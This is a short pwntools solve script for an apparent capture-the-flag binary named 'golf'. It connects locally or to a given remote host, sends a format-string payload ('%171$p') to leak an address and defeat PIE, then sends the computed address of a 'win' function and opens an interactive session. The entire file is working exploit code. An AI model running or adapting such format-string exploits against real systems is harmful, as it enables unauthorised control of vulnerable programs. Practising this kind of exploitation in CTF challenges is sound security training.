from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./golf"
exe = ELF(_path)
context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

chall = conn()

def _op(_rgx, _data):
    chall.sendafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    payload = b'%171$p'
    _op(b'your name?', payload + b'\n')
    chall.recvuntil(b'hello: ')
    exe.address = int(chall.recvline()[:-1].decode(), 16) - 0x1223
    print(hex(exe.sym['win']))
    _op(b'aim at!: ', hex(exe.sym['win']).encode() + b'\n')
    check()

if __name__ == "__main__":
    main()
